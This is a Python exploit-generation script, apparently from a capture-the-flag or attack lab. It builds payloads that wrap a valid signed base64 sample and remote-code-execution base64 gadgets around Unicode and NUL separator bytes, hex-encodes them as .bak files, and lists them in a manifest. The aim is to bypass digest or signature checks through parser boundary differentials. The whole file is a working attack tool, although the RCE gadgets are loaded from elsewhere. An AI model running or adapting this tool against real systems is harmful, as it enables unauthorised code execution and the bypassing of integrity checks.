#!/usr/bin/env python3
"""Build inner b64+digest Unicode boundary differential payloads."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-unicode-boundary-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_rce_b64_files() -> list[Path]:
    dirs = sorted((HERE / "rce-gadget-output").glob("*/remote_flag"))
    if not dirs:
        raise SystemExit("no rce-gadget-output remote_flag dir found; run rce_gadget_variant_lab.py first")
    return sorted(dirs[-1].glob("*.b64.txt"))


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    valid_inner = valid_b64 + valid_digest

    separators: list[tuple[str, bytes]] = [
        ("utf8_bom", b"\xef\xbb\xbf"),
        ("nbsp", b"\xc2\xa0"),
        ("zwsp", b"\xe2\x80\x8b"),
        ("word_joiner", b"\xe2\x81\xa0"),
        ("replacement", b"\xef\xbf\xbd"),
        ("cucumber_utf8", "🥒".encode("utf-8")),
        ("nul", b"\x00"),
    ]
    patterns = [
        ("valid_sep_rce_digest", lambda rce, sep: valid_b64 + sep + rce + valid_digest),
        ("rce_sep_valid_digest", lambda rce, sep: rce + sep + valid_b64 + valid_digest),
        ("valid_digest_sep_rce_digest", lambda rce, sep: valid_inner + sep + rce + valid_digest),
        ("rce_digest_sep_valid_digest", lambda rce, sep: rce + valid_digest + sep + valid_inner),
        ("valid_sep_rce_sep_digest", lambda rce, sep: valid_b64 + sep + rce + sep + valid_digest),
        ("rce_sep_valid_sep_digest", lambda rce, sep: rce + sep + valid_b64 + sep + valid_digest),
    ]

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)

    generated = []
    for variant_path in latest_rce_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for sep_name, sep in separators:
            for pattern_name, builder in patterns:
                inner = builder(rce_b64, sep)
                body = outer_hex(inner)
                label = safe(f"{len(generated):03d}_{pattern_name}_{sep_name}_{variant_name}.bak")
                dst = payload_dir / label
                dst.write_bytes(body)
                generated.append(
                    {
                        "label": label,
                        "selected_file": str(dst.relative_to(HERE)),
                        "loader_target": "rce_inner_unicode_boundary",
                        "rce_variant": variant_name,
                        "pattern": pattern_name,
                        "separator": sep_name,
                        "separator_hex": sep.hex(),
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE b64 share one decoded inner text with non-ASCII boundary bytes",
                    }
                )

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "selected_count": len(generated),
        "selected": generated,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = [
        "# inner_unicode_boundary_payloads",
        "",
        f"sample_id: {sample['id']}",
        f"selected_count: {len(generated)}",
        "",
    ]
    for rec in generated[:120]:
        lines.append(
            f"- variant=`{rec['rce_variant']}` pattern=`{rec['pattern']}` "
            f"sep=`{rec['separator']}` file=`{rec['selected_file']}`"
        )
    (out_dir / "manifest.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    return 0 if generated else 1


if __name__ == "__main__":
    raise SystemExit(main())
